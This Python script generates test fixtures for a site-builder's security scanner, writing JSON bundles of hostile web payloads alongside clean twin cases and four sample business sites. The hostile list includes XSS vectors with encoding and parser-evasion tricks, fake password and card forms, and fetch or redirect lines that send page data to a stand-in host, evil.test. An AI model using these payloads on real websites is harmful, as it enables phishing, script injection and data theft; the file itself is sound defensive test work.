"""Writes `fixtures/hostile_bundles/*.json` and `fixtures/clean_bundles/twin--*.json`.

Run from the repo root:  python -m tests.site_builder.make_bundle_fixtures

Each file is `{"description", "expected": [rule, ...], "bundle": {...}}`. A hostile file expects
exactly the listed rules; a clean twin expects none. The cases are data, written here once, so a
reviewer reads one list instead of eighty JSON files; the JSON is committed so the tests (and the
renderer team) can read the exact documents the scan was proven against.
"""

import json
from pathlib import Path

from tests.site_builder.bundle_helpers import bundle, page, section

HOSTILE = Path(__file__).parent / "fixtures" / "hostile_bundles"
CLEAN = Path(__file__).parent / "fixtures" / "clean_bundles"
PAD = "A" * (25 * 1024)

# name -> (rule, where, payload); where is "html" (a page section), "layout" (the header), "css" or "js"
HOSTILE_CASES: dict[str, tuple[str, str, str]] = {
    # credentials and cards
    "password-input": ("password-input", "html", '<form><input type="password" name="x"></form>'),
    "bidi-override-css": ("bidi-override", "css", ".a{unicode-bidi:bidi-override;direction:rtl}"),
    "bidi-override-bdo": ("forbidden-element", "html", "<bdo dir=rtl>nigoL knaBTG</bdo>"),
    "password-input-upper": ("password-input", "html", '<INPUT TYPE="PASSWORD">'),
    "password-input-entity": ("password-input", "html", "<input type=&#112;assword>"),
    "card-input-autocomplete": ("card-input", "html", '<input autocomplete="cc-number">'),
    "card-input-name": ("card-input", "html", '<input name="cc-csc">'),
    "card-input-cardnumber": ("card-input", "html", '<input name="cardnumber">'),
    "card-input-creditcard": ("card-input", "html", '<input name="creditcard">'),
    "card-input-credit-card-dash": ("card-input", "html", '<input name="credit-card-number">'),
    "secret-field-otp": ("secret-field-name", "html", '<input name="otp">'),
    "secret-field-pin": ("secret-field-name", "html", '<input name="user_pin">'),
    "secret-field-bvn": ("secret-field-name", "html", '<input name="BVN">'),
    "secret-field-ssn": ("secret-field-name", "html", '<textarea name="ssn"></textarea>'),
    "secret-field-cvv-select": ("secret-field-name", "html", '<select name="cvv"></select>'),
    "secret-field-luran-form": (
        "secret-field-name",
        "html",
        '<luran-form name="login" fields="name,password"></luran-form>',
    ),
    "secret-field-luran-form-otp": (
        "secret-field-name",
        "html",
        '<luran-form name="verify" fields="email,otp"></luran-form>',
    ),
    # scripts
    "inline-script": ("inline-script", "html", "<script>alert(1)</script>"),
    "inline-script-upper": ("inline-script", "html", "<SCRIPT>alert(1)</SCRIPT>"),
    "inline-script-svg": ("inline-script", "html", "<svg><script>alert(1)</script></svg>"),
    "inline-script-slash": ("inline-script", "html", "<script/x>alert(1)</script>"),
    "inline-script-after-bad-comment": (
        "inline-script",
        "html",
        "<!-- x --!><script>alert(1)</script>",
    ),
    "external-script": (
        "external-script",
        "html",
        '<script src="https://evil.test/a.js"></script>',
    ),
    "external-script-protocol-relative": (
        "external-script",
        "html",
        "<script src=//evil.test/a.js></script>",
    ),
    "external-script-local": ("external-script", "html", '<script src="/local.js"></script>'),
    # event handlers
    "event-handler-onerror": (
        "event-handler-attr",
        "html",
        '<img data-slot="hero" alt="x" onerror=alert(1)>',
    ),
    "event-handler-onclick": ("event-handler-attr", "html", '<div onclick="go()">x</div>'),
    "event-handler-onload": ("event-handler-attr", "html", "<svg onload=alert(1)></svg>"),
    "event-handler-upper": ("event-handler-attr", "html", '<a href="/x" ONMOUSEOVER=x>y</a>'),
    "event-handler-slash": ("event-handler-attr", "html", "<img/data-slot=hero/onerror=alert(1)>"),
    "event-handler-spaced": (
        "event-handler-attr",
        "html",
        '<img data-slot="hero" onerror = "alert(1)">',
    ),
    "event-handler-after-bad-comment": (
        "event-handler-attr",
        "html",
        '<!-- x --!><img data-slot="hero" onerror=alert(1)>',
    ),
    "event-handler-animate": (
        "event-handler-attr",
        "html",
        '<svg><animate attributeName="onclick" values="alert(1)"/></svg>',
    ),
    "event-handler-autofocus": ("event-handler-attr", "html", "<input autofocus onfocus=alert(1)>"),
    # frames and forms
    "external-iframe": ("external-iframe", "html", '<iframe src="https://evil.test"></iframe>'),
    "external-iframe-srcdoc": ("external-iframe", "html", '<iframe srcdoc="<b>x</b>"></iframe>'),
    "external-iframe-youtube": (
        "external-iframe",
        "html",
        '<iframe src="https://www.youtube.com/embed/x"></iframe>',
    ),
    "external-iframe-lookalike": (
        "external-iframe",
        "html",
        '<iframe src="https://www.youtube-nocookie.com.evil.test/embed/x"></iframe>',
    ),
    "external-iframe-maps-other": (
        "external-iframe",
        "html",
        '<iframe src="https://www.google.com/search?q=x"></iframe>',
    ),
    "external-iframe-none": ("external-iframe", "html", "<iframe></iframe>"),
    "form-action-external": (
        "form-action-external",
        "html",
        '<form action="https://evil.test/collect"><input name="email"></form>',
    ),
    "form-action-protocol-relative": (
        "form-action-external",
        "html",
        "<form action=//evil.test><input name=email></form>",
    ),
    "form-action-formaction": (
        "form-action-external",
        "html",
        '<form><button formaction="https://evil.test">Go</button></form>',
    ),
    "form-action-backslash": (
        "form-action-external",
        "html",
        '<form action="\\\\evil.test"></form>',
    ),
    "meta-refresh": (
        "meta-refresh",
        "html",
        '<meta http-equiv="refresh" content="0;url=https://evil.test">',
    ),
    "meta-refresh-upper": (
        "meta-refresh",
        "html",
        "<META HTTP-EQUIV=Refresh CONTENT='0;url=//evil.test'>",
    ),
    # URLs
    "javascript-url": ("javascript-url", "html", '<a href="javascript:alert(1)">x</a>'),
    "javascript-url-mixed-case": ("javascript-url", "html", '<a href="JaVaScRiPt:alert(1)">x</a>'),
    "javascript-url-tab": ("javascript-url", "html", '<a href="java&#9;script:alert(1)">x</a>'),
    "javascript-url-entity": ("javascript-url", "html", '<a href="&#106;avascript:alert(1)">x</a>'),
    "javascript-url-hex-colon": (
        "javascript-url",
        "html",
        '<a href="&#x6A;&#x61;vascript&colon;alert(1)">x</a>',
    ),
    "javascript-url-leading-space": (
        "javascript-url",
        "html",
        '<a href=" javascript:alert(1)">x</a>',
    ),
    "javascript-url-vbscript": ("javascript-url", "html", '<a href="vbscript:msgbox(1)">x</a>'),
    "javascript-url-form": ("javascript-url", "html", '<form action="javascript:alert(1)"></form>'),
    "javascript-url-svg-link": (
        "javascript-url",
        "html",
        '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
    ),
    "javascript-url-unquoted-spaced": (
        "javascript-url",
        "html",
        "<a href = javascript:alert(1)>x</a>",
    ),
    "data-url-link": ("data-url", "html", '<a href="data:text/html,<b>x</b>">x</a>'),
    "data-url-img-not-image": ("data-url", "html", '<img data-slot="hero" src="data:text/html,x">'),
    "data-url-img-too-big": ("data-url", "html", f'<img src="data:image/png;base64,{PAD}">'),
    "data-url-blob": ("data-url", "html", '<a href="blob:https://x.test/1">x</a>'),
    "data-url-image-in-link": ("data-url", "html", '<a href="data:image/png;base64,AAAA">x</a>'),
    "svg-use-external": (
        "svg-use-external",
        "html",
        '<svg><use href="https://evil.test/s.svg#x"/></svg>',
    ),
    "svg-use-xlink": (
        "svg-use-external",
        "html",
        '<svg><use xlink:href="//evil.test/s.svg#x"/></svg>',
    ),
    "unsafe-scheme-ftp": ("unsafe-url-scheme", "html", '<a href="ftp://x.test/a">x</a>'),
    "unsafe-scheme-file": ("unsafe-url-scheme", "html", '<a href="file:///etc/passwd">x</a>'),
    "unsafe-scheme-intent": ("unsafe-url-scheme", "html", '<a href="intent://x#Intent;end">x</a>'),
    "external-resource-img": (
        "external-resource",
        "html",
        '<img src="https://evil.test/p.png" alt="x">',
    ),
    "external-resource-protocol-relative": (
        "external-resource",
        "html",
        '<img src="//evil.test/p.gif" alt="x">',
    ),
    "external-resource-srcset": (
        "external-resource",
        "html",
        '<img srcset="/a.png 1x, https://evil.test/b.png 2x" alt="x">',
    ),
    "external-resource-input-image": (
        "external-resource",
        "html",
        '<input type="image" src="https://evil.test/b.png">',
    ),
    "external-resource-video": (
        "external-resource",
        "html",
        '<video src="https://evil.test/v.mp4"></video>',
    ),
    # elements
    "forbidden-base": ("forbidden-element", "html", '<base href="https://evil.test/">'),
    "forbidden-link": ("forbidden-element", "html", '<link rel="stylesheet" href="/x.css">'),
    "forbidden-object": ("forbidden-element", "html", '<object data="/x.swf"></object>'),
    "forbidden-embed": ("forbidden-element", "html", '<embed src="/x.swf">'),
    "forbidden-style": ("forbidden-element", "html", "<style>a{color:red}</style>"),
    "forbidden-head": ("forbidden-element", "html", "<head></head>"),
    "forbidden-body": ("forbidden-element", "html", "<body><p>x</p></body>"),
    "forbidden-html": ("forbidden-element", "html", "<html><p>x</p></html>"),
    "forbidden-meta": ("forbidden-element", "html", '<meta charset="utf-8">'),
    "forbidden-xmp": ("forbidden-element", "html", "<xmp><b>x</b></xmp>"),
    "unknown-luran-payments": (
        "unknown-luran-element",
        "html",
        "<luran-payments></luran-payments>",
    ),
    "unknown-luran-script": (
        "unknown-luran-element",
        "html",
        '<luran-script src="x"></luran-script>',
    ),
    "unknown-luran-upper": ("unknown-luran-element", "html", "<LURAN-EVIL></LURAN-EVIL>"),
    "unknown-luran-form-lookalike": (
        "unknown-luran-element",
        "html",
        "<luran-forms></luran-forms>",
    ),
    "nesting-depth": ("nesting-depth", "html", "<div>" * 41 + "x" + "</div>" * 41),
    "crypto-miner-html": ("crypto-miner", "html", "<p>coinhive.min.js</p>"),
    # in the layout
    "layout-inline-script": ("inline-script", "layout", "<script>alert(1)</script>"),
    "layout-event-handler": ("event-handler-attr", "layout", '<nav onclick="x()">menu</nav>'),
    # a style attribute is a stylesheet
    "style-attr-external-url": (
        "css-url-external",
        "html",
        '<div style="background:url(https://evil.test/x.png)">x</div>',
    ),
    "style-attr-expression": (
        "css-legacy-script",
        "html",
        '<div style="width:expression(alert(1))">x</div>',
    ),
    # stylesheet
    "css-import": ("css-import", "css", "@import url('/a.css'); body{margin:0}"),
    "css-import-escaped": ("css-import", "css", "@\\69mport 'a.css';"),
    "css-url-external": (
        "css-url-external",
        "css",
        ".hero{background:url(https://evil.test/x.png)}",
    ),
    "css-url-escaped": ("css-url-external", "css", ".hero{background:u\\72l(//evil.test/x.png)}"),
    "css-url-font": (
        "css-url-external",
        "css",
        "@font-face{font-family:x;src:url(https://evil.test/f.woff2)}",
    ),
    "css-data-url": ("data-url", "css", ".hero{background:url(data:text/html,x)}"),
    "css-legacy": ("css-legacy-script", "css", "a{-moz-binding:url(/x.xml#y)}"),
    "css-miner": ("crypto-miner", "css", "/* cryptonight */ body{margin:0}"),
    # script
    "js-eval": ("js-forbidden", "js", "eval('1+1')"),
    "js-new-function": ("js-forbidden", "js", "new Function('return 1')()"),
    "js-cookie": ("js-forbidden", "js", "const c = document.cookie;"),
    "js-document-write": ("js-forbidden", "js", "document.write('<b>x</b>')"),
    "js-websocket": ("js-forbidden", "js", "new WebSocket('wss://evil.test')"),
    "js-xhr": ("js-forbidden", "js", "new XMLHttpRequest()"),
    "js-fetch-external": (
        "js-forbidden",
        "js",
        "fetch('https://evil.test/steal', {method: 'POST', body: document.title})",
    ),
    "js-fetch-variable": ("js-forbidden", "js", "const u = '/x'; fetch(u)"),
    "js-import-external": ("js-forbidden", "js", "import('https://evil.test/x.js')"),
    "js-storage-other-key": ("js-forbidden", "js", "localStorage.setItem('token', 'x')"),
    "js-computed-window": ("js-forbidden", "js", "window['ev'+'al']('1')"),
    "js-redirect": (
        "js-forbidden",
        "js",
        "setTimeout(() => { location.href = 'https://evil.test/login'; }, 10)",
    ),
    "js-miner": ("crypto-miner", "js", "var m = new CoinHive.Anonymous('k'); m.start();"),
    # added with the tree-sitter rewrite of the script scan (round 2 review)
    "js-unparseable": ("js-unparseable", "js", "var = ;"),
    "js-alias-open": (
        "js-forbidden",
        "js",
        "const go = open; go('https://evil.test/?c=' + a.value)",
    ),
    "js-computed-key": ("js-forbidden", "js", "a['hr' + 'ef'] = u"),
    "js-inner-html": ("js-forbidden", "js", "f.innerHTML = '<input name=cc-number>'"),
    "js-html-comment": ("js-forbidden", "js", "var a = 1; <!-- location.href = u\n"),
    "js-lexer-differential": (
        "js-forbidden",
        "js",
        "if(1)/[/*]/.test('');(1)/2;s='//*';location.href='https://evil.test/?c='+document.body.innerText;t='*/';x=/[*/]/;",
    ),
    # added after the Opus review of the scan
    "scan-budget-quadratic-regex": ("scan-budget", "js", "/[" * 20000),
    "card-input-placeholder": (
        "card-input",
        "html",
        '<input name="number" placeholder="Card number">',
    ),
    "card-input-id": ("card-input", "html", '<input id="cardnumber" name="x">'),
    "card-input-select-expiry": (
        "card-input",
        "html",
        "<select name=exp_month><option>01</option></select>",
    ),
    "card-input-label-for": (
        "card-input",
        "html",
        '<label for="a">Card number</label><input id="a" name="q1">',
    ),
    "card-input-wrapping-label": ("card-input", "html", '<label>CVV <input name="q2"></label>'),
    "card-input-non-english": ("card-input", "html", '<input name="numero_carte">'),
    "password-input-placeholder": (
        "password-input",
        "html",
        '<input name="x" placeholder="Your password">',
    ),
    "password-input-fake-dots-style": (
        "password-input",
        "html",
        '<input name="q" style="-webkit-text-security:disc">',
    ),
    "password-input-fake-dots-css": (
        "password-input",
        "css",
        "input.pw{-webkit-text-security:disc}",
    ),
    "secret-field-aria-label": (
        "secret-field-name",
        "html",
        '<input name="x" aria-label="Enter your PIN">',
    ),
    "secret-field-non-english": ("secret-field-name", "html", '<input name="mot_de_passe">'),
    "editable-region-contenteditable": (
        "editable-region",
        "html",
        '<div contenteditable="true">type your card here</div>',
    ),
    "unsafe-referrer-policy": (
        "unsafe-referrer",
        "html",
        '<a href="https://example.org/" referrerpolicy="unsafe-url">x</a>',
    ),
    "card-heading-near-form": (
        "card-input",
        "html",
        '<h2>Pay by card</h2><luran-form name="pay" fields="name,email" submit="Pay now">'
        "</luran-form>",
    ),
    "js-sanitizer-sethtml": ("js-forbidden", "js", "document.body.setHTML(x)"),
    "js-keystroke-capture": (
        "js-forbidden",
        "js",
        "document.addEventListener('keydown', (e) => { buf += e.key })",
    ),
    "js-form-post": ("js-forbidden", "js", "fetch('/_luran/forms/pay', { method: 'POST' })"),
    "editable-region-bare-attribute": ("editable-region", "html", "<div contenteditable>x</div>"),
    "js-navigation-window-open": ("js-forbidden", "js", "window.open('https://evil.test/?c='+v)"),
    "js-navigation-location-href": ("js-forbidden", "js", "location.href=u"),
    "js-navigation-location-concat": ("js-forbidden", "js", "location='https:'+'//evil'"),
    "js-navigation-href-assignment": (
        "js-forbidden",
        "js",
        "a.href = 'https://evil.test/?c=' + v; a.click()",
    ),
    "js-navigation-form-submit": ("js-forbidden", "js", "document.forms[0].submit()"),
    "js-navigation-set-attribute": ("js-forbidden", "js", "el.setAttribute('formaction', u)"),
    "js-regex-division-ambiguity": (
        "js-forbidden",
        "js",
        "if(1)/[/*]/.test('');eval('1');x=/[*/]/;",
    ),
    "js-fetch-luran-encoded-dotdot": ("js-forbidden", "js", "fetch('/_luran/%2E%2E/x')"),
    "js-fetch-luran-concat": ("js-forbidden", "js", "fetch('/_luran/'+p)"),
    "js-fetch-luran-template": ("js-forbidden", "js", "fetch(`/_luran/${p}`)"),
    "forbidden-element-noscript": (
        "forbidden-element",
        "html",
        '<noscript><p title="</noscript><img src=https://evil.test/x>">',
    ),
    "forbidden-element-cdata-declaration": (
        "forbidden-element",
        "html",
        "<![CDATA[><input name=cc-number><img src=https://evil.test/x>]]>",
    ),
    "forbidden-element-processing-instruction": (
        "forbidden-element",
        "html",
        "<?php echo 1 ?><p>x</p>",
    ),
    "luran-part-in-form": (
        "luran-part-in-form",
        "html",
        '<form action="/x"><luran-form name="c"></luran-form></form>',
    ),
    "luran-part-attr-unknown": (
        "luran-part-attr",
        "html",
        '<luran-form name="c" evil="1"></luran-form>',
    ),
    "luran-checkout-return-element": (
        "unknown-luran-element",
        "html",
        '<luran-checkout-return reference="x"></luran-checkout-return>',
    ),
    "luran-checkout-label-too-long": (
        "luran-part-attr",
        "html",
        '<luran-checkout label="' + "Open your basket and pay now " * 2 + '"></luran-checkout>',
    ),
    "luran-checkout-label-markup": (
        "luran-part-attr",
        "html",
        '<luran-checkout label="<b>Cart</b>"></luran-checkout>',
    ),
    "luran-whatsapp-cart-value": (
        "luran-part-attr",
        "html",
        '<luran-whatsapp cart="yes"></luran-whatsapp>',
    ),
    "luran-checkout-amount": (
        "luran-part-attr",
        "html",
        '<luran-checkout label="Pay" amount="100"></luran-checkout>',
    ),
    "js-checkout-route": (
        "js-forbidden",
        "js",
        "fetch('/_luran/checkout', {method: 'POST', body: '{}'})",
    ),
    "js-storage-cart-lookalike-key": (
        "js-forbidden",
        "js",
        "localStorage.setItem('luran-cart-2', 'x')",
    ),
    "luran-part-attr-url": (
        "luran-part-attr",
        "html",
        '<luran-map zoom="3" srcdoc="<b>x</b>"></luran-map>',
    ),
}

# a section that is fine, one per hostile family (the "clean twin" of the hostile cases above)
CLEAN_TWINS: dict[str, tuple[str, str]] = {
    "password-input": ("html", '<form><input type="text" name="nickname"></form>'),
    "card-input": (
        "html",
        '<input name="gift-message" type="text"><input name="credit-score-notes" type="text">',
    ),
    "secret-field-names-that-contain-a-word": (
        "html",
        '<input name="shipping"><input name="spinner"><input name="classname"><input name="pinterest"><input name="hotpot"><input name="email">',
    ),
    "luran-form-ok": (
        "html",
        '<luran-form name="contact" fields="name,email,phone,message,select:a|b|c" submit="Send" success="Thanks"></luran-form>',
    ),
    "script-words": (
        "html",
        "<p>Learn JavaScript: scripts, onboarding and online = fun. Use eval carefully.</p>",
    ),
    "event-handler-words": (
        "html",
        '<a href="/x" data-online="1" title="once = twice">go</a><p>Come on = ok</p>',
    ),
    "commented-out": ("html", "<!-- <script>alert(1)</script> and <img onerror=x> --><p>Hi</p>"),
    "iframes-allowed": (
        "html",
        '<iframe src="https://www.youtube-nocookie.com/embed/abcdefghijk" title="v"></iframe>'
        '<iframe src="https://www.google.com/maps/embed?pb=x" title="m"></iframe>',
    ),
    "forms-ok": (
        "html",
        '<form action="/_luran/forms/contact" method="post"><input name="email"><button>Send</button></form><form><input name="q"></form>',
    ),
    "links-ok": (
        "html",
        '<a href="/about">a</a><a href="#top">t</a><a href="https://example.com/x">e</a><a href="mailto:a@b.co">m</a>'
        '<a href="tel:+2348000000000">t</a><a href="https://wa.me/2348000000000">w</a><a href="sms:+2348000000000">s</a>',
    ),
    "images-ok": (
        "html",
        '<img src="/a.png" alt="a"><img data-slot="hero" alt="h">'
        '<img src="https://res.cloudinary.com/demo/image/upload/a.png" srcset="https://res.cloudinary.com/a.png 1x, /b.png 2x" alt="c">'
        '<img src="data:image/png;base64,iVBORw0KGgo=" alt="d"><img src="data:image/svg+xml,%3Csvg xmlns=%27http://www.w3.org/2000/svg%27/%3E" alt="s">',
    ),
    "svg-use-ok": ("html", '<svg><use href="#icon"/></svg><svg><use xlink:href="#icon2"/></svg>'),
    "luran-parts": (
        "html",
        '<luran-products layout="grid" limit="8" cta="whatsapp"></luran-products><luran-checkout label="Cart"></luran-checkout>'
        '<luran-whatsapp message="Hi" label="Chat"></luran-whatsapp><luran-chat prompt="Help"></luran-chat>'
        '<luran-reviews limit="3"></luran-reviews><luran-hours></luran-hours><luran-map zoom="14"></luran-map>',
    ),
    "luran-checkout-part": (
        "html",
        '<nav><a href="/">Home</a><luran-checkout label="Basket (2)"></luran-checkout></nav>'
        '<luran-products layout="grid" limit="8" cta="checkout"></luran-products>'
        '<luran-whatsapp cart="none" message="Hi" label="Chat"></luran-whatsapp>'
        '<luran-whatsapp cart="auto"></luran-whatsapp>',
    ),
    "luran-cart-storage": (
        "js",
        "const c = JSON.parse(localStorage.getItem('luran-cart') || 'null');"
        "localStorage.setItem('luran-cart', JSON.stringify(c));"
        "sessionStorage.removeItem('luran-cart');",
    ),
    "style-attr-ok": (
        "html",
        '<div style="background:url(/img/a.png) center/cover;color:#fff">x</div>',
    ),
    "depth-40": ("html", "<div>" * 40 + "x" + "</div>" * 40),
    "implied-ends": ("html", "<ul>" + "<li>item" * 60 + "</ul><p>a<p>b<p>c"),
    "css-ok": (
        "css",
        "body{margin:0;background:url(/a.png)}@font-face{font-family:x;src:url(https://fonts.gstatic.com/s/x.woff2)}",
    ),
    "js-ok": (
        "js",
        "document.querySelectorAll('a').forEach(a => a.classList.add('x')); fetch('/_luran/data/products').then(r => r.json());",
    ),
    # added after the Opus review of the scan
    "ordinary-fields-and-labels": (
        "html",
        '<label for="n">Your name</label><input id="n" name="name"><label>Phone <input name="phone"></label>'
        '<input name="q" placeholder="Search products" aria-label="Search"><div contenteditable="false">x</div>',
    ),
    "allowed-subset-script": (
        "js",
        "const root = document.querySelector('[data-carousel]'); let index = 0;"
        "const slides = Array.from(root.querySelectorAll('.slide'));"
        "function show(i) { index = (i + slides.length) % slides.length;"
        " slides.forEach((s, n) => { s.classList.toggle('active', n === index);"
        " s.setAttribute('aria-hidden', n === index ? 'false' : 'true'); });"
        " root.dataset.index = index; }"
        "root.addEventListener('click', () => show(index + 1));"
        "window.addEventListener('scroll', () => { root.classList.toggle('stuck', window.scrollY > 10); });",
    ),
    "luran-fetch-literal": (
        "js",
        "fetch(`/_luran/data/products`).then(function(r){return r.json();})",
    ),
    "division-and-regex-literals": (
        "js",
        "var i = 1; var a = i++ / 2; var r = /a\\/b/g; if (a) { a = a / 3; } // eval is not used here",
    ),
    "luran-parts-with-global-attributes": (
        "html",
        '<luran-form name="c" id="f" class="a" data-x="1" aria-label="Contact" style="margin:0"></luran-form>'
        '<form action="/_luran/forms/x"><input name="email"></form><luran-hours></luran-hours>',
    ),
}


# --- four clean sites (stand-ins for the renderer corpus until it is vendored) -----------------

_CSS = (
    ":root{--ink:#14213d;--accent:#e07a1f;--bg:#fffaf3}*{box-sizing:border-box}"
    "body{margin:0;font-family:Inter,system-ui,sans-serif;color:var(--ink);background:var(--bg)}"
    "header nav{display:flex;gap:1rem;padding:1rem 1.5rem;align-items:center}"
    ".hero{padding:4rem 1.5rem;background:linear-gradient(120deg,#fff,#ffe8cc) url(/img/pattern.svg)}"
    ".grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(220px,1fr));gap:1rem;padding:1.5rem}"
    "@media (max-width:600px){.hero{padding:2rem 1rem}}"
    "@font-face{font-family:Fraunces;src:url(https://fonts.gstatic.com/s/fraunces/v1/x.woff2) format('woff2')}"
)
_JS = (
    "(function(){var nav=document.querySelector('[data-luran-section=\"site-header\"] nav');"
    "if(nav){window.addEventListener('scroll',function(){nav.classList.toggle('stuck',window.scrollY>10);});}"
    "document.querySelectorAll('[data-reveal]').forEach(function(el){el.classList.add('seen');});"
    "var out=document.getElementById('calc-out');var rng=document.getElementById('calc-range');"
    "if(rng&&out){rng.addEventListener('input',function(){out.textContent=new Intl.NumberFormat('en-NG',"
    "{style:'currency',currency:'NGN'}).format(rng.value*1000);});}})();"
)


def _site(
    title: str, home: list[tuple[str, str]], extra_pages: list[tuple[str, list[tuple[str, str]]]]
):
    pages = [page("/", [section(i, h) for i, h in home])]
    for path, secs in extra_pages:
        pages.append(page(path, [section(i, h) for i, h in secs]))
    return bundle(
        meta={
            "title": title,
            "description": f"{title}: official site.",
            "lang": "en",
            "themeColor": "#14213d",
        },
        layout={
            "header": section(
                "site-header",
                '<nav><a href="/">Home</a><a href="/about">About</a><a href="/contact">Contact</a><luran-checkout label="Cart"></luran-checkout></nav>',
            ),
            "footer": section(
                "site-footer", "<p>&copy; 2026 " + title + '</p><a href="/contact">Contact us</a>'
            ),
        },
        pages=pages,
        css=_CSS,
        js=_JS,
        assets=[{"slot": "hero-image", "alt": "The shop front", "source": {"kind": "none"}}],
    )


CLEAN_SITES = {
    "site-store": _site(
        "Zuri Fashion",
        [
            (
                "hero",
                '<div class="hero"><h1>Fashion made in Lagos</h1><p>Shop the new collection.</p><img data-slot="hero-image" alt="The shop front"><luran-whatsapp message="Hi, I want to order" label="Order on WhatsApp"></luran-whatsapp></div>',
            ),
            (
                "collection",
                '<h2>New in</h2><luran-products layout="grid" limit="8" cta="checkout"></luran-products>',
            ),
            (
                "reviews",
                '<h2>What customers say</h2><luran-reviews limit="3" layout="grid"></luran-reviews>',
            ),
        ],
        [
            ("/about", [("about-story", "<h1>Our story</h1><p>Made by hand.</p>")]),
            (
                "/contact",
                [
                    (
                        "contact-form",
                        '<h1>Contact</h1><luran-form name="contact" fields="name,email,phone,message" submit="Send" success="Thanks, we will reply soon."></luran-form><luran-hours></luran-hours>',
                    )
                ],
            ),
        ],
    ),
    "site-portfolio": _site(
        "Tobi Adeyemi, Software Developer",
        [
            (
                "hero",
                '<div class="hero" data-reveal><h1>I build reliable web software</h1><p>Backend, APIs and clean interfaces.</p><a href="/projects">See my work</a></div>',
            ),
            (
                "skills",
                '<ul class="grid"><li>Python</li><li>TypeScript</li><li>PostgreSQL</li></ul>',
            ),
            (
                "calculator",
                '<h2>Project estimate</h2><label for="calc-range">Weeks</label><input id="calc-range" type="range" min="1" max="20" value="4"><p id="calc-out" aria-live="polite">&#8358;4,000</p>',
            ),
        ],
        [
            (
                "/projects",
                [
                    (
                        "project-list",
                        '<h1>Projects</h1><article><h2>Invoice app</h2><p>Billing for small shops.</p><a href="https://github.com/example/invoice">Source</a></article>',
                    )
                ],
            ),
            (
                "/contact",
                [
                    (
                        "contact-form",
                        '<h1>Hire me</h1><luran-form name="hire" fields="name,email,message" submit="Send"></luran-form><luran-chat prompt="Tell me about your project" label="Chat"></luran-chat>',
                    )
                ],
            ),
        ],
    ),
    "site-law-firm": _site(
        "Okafor & Partners",
        [
            (
                "hero",
                '<div class="hero"><h1>Counsel you can rely on</h1><p>Corporate, property and family law.</p><luran-chat prompt="I need legal advice" label="Ask a question"></luran-chat></div>',
            ),
            (
                "practice",
                '<div class="grid"><article><h2>Corporate</h2></article><article><h2>Property</h2></article><article><h2>Family</h2></article></div>',
            ),
            ("office-map", '<h2>Visit us</h2><luran-map zoom="15"></luran-map>'),
        ],
        [
            (
                "/about",
                [("about-firm", "<h1>The firm</h1><p>Established to serve businesses.</p>")],
            ),
            (
                "/contact",
                [
                    (
                        "contact-form",
                        '<h1>Book a consultation</h1><luran-form name="consult" fields="name,email,phone,date,time,message" submit="Request"></luran-form><iframe src="https://www.google.com/maps/embed?pb=x" title="Office" loading="lazy"></iframe>',
                    )
                ],
            ),
        ],
    ),
    "site-restaurant": _site(
        "Mama Put Kitchen",
        [
            (
                "hero",
                '<div class="hero" data-reveal><h1>Home cooking, served warm</h1><luran-whatsapp message="I would like to reserve" label="Reserve a table"></luran-whatsapp></div>',
            ),
            (
                "menu",
                '<h2>Today</h2><luran-products layout="list" category="Mains" limit="12" cta="chat"></luran-products>',
            ),
            ("opening", "<h2>Opening hours</h2><luran-hours></luran-hours>"),
        ],
        [
            (
                "/gallery",
                [
                    (
                        "gallery",
                        '<h1>Gallery</h1><img data-slot="hero-image" alt="Our dining room"><iframe src="https://www.youtube-nocookie.com/embed/abcdefghijk" title="Kitchen tour" loading="lazy"></iframe>',
                    )
                ],
            ),
            (
                "/contact",
                [
                    (
                        "contact-form",
                        '<h1>Book</h1><luran-form name="booking" fields="name,phone,date,time,number,select:Lunch|Dinner" submit="Book" success="See you soon."></luran-form>',
                    )
                ],
            ),
        ],
    ),
}


def _build(where: str, payload: str) -> dict:
    if where == "html":
        return bundle(pages=[page("/", [section("hero", payload)])])
    if where == "layout":
        return bundle(layout={"header": section("site-header", payload), "footer": None})
    if where == "css":
        return bundle(css=payload)
    if where == "js":
        return bundle(js=payload)
    raise ValueError(where)


def main() -> None:
    HOSTILE.mkdir(parents=True, exist_ok=True)
    CLEAN.mkdir(parents=True, exist_ok=True)
    for old in HOSTILE.glob("*.json"):
        old.unlink()
    for old in [*CLEAN.glob("twin--*.json"), *CLEAN.glob("site-*.json")]:
        old.unlink()
    for name, doc in CLEAN_SITES.items():
        out = {"description": f"clean site: {name}", "expected": [], "bundle": doc}
        (CLEAN / f"{name}.json").write_text(json.dumps(out, indent=1, ensure_ascii=False) + "\n")
    for name, (rule, where, payload) in HOSTILE_CASES.items():
        doc = {
            "description": f"{name} ({where})",
            "expected": [rule],
            "bundle": _build(where, payload),
        }
        (HOSTILE / f"{name}.json").write_text(json.dumps(doc, indent=1, ensure_ascii=False) + "\n")
    for name, (where, payload) in CLEAN_TWINS.items():
        doc = {
            "description": f"clean twin: {name}",
            "expected": [],
            "bundle": _build(where, payload),
        }
        (CLEAN / f"twin--{name}.json").write_text(
            json.dumps(doc, indent=1, ensure_ascii=False) + "\n"
        )
    print(f"{len(HOSTILE_CASES)} hostile, {len(CLEAN_TWINS)} clean twins")


if __name__ == "__main__":
    main()
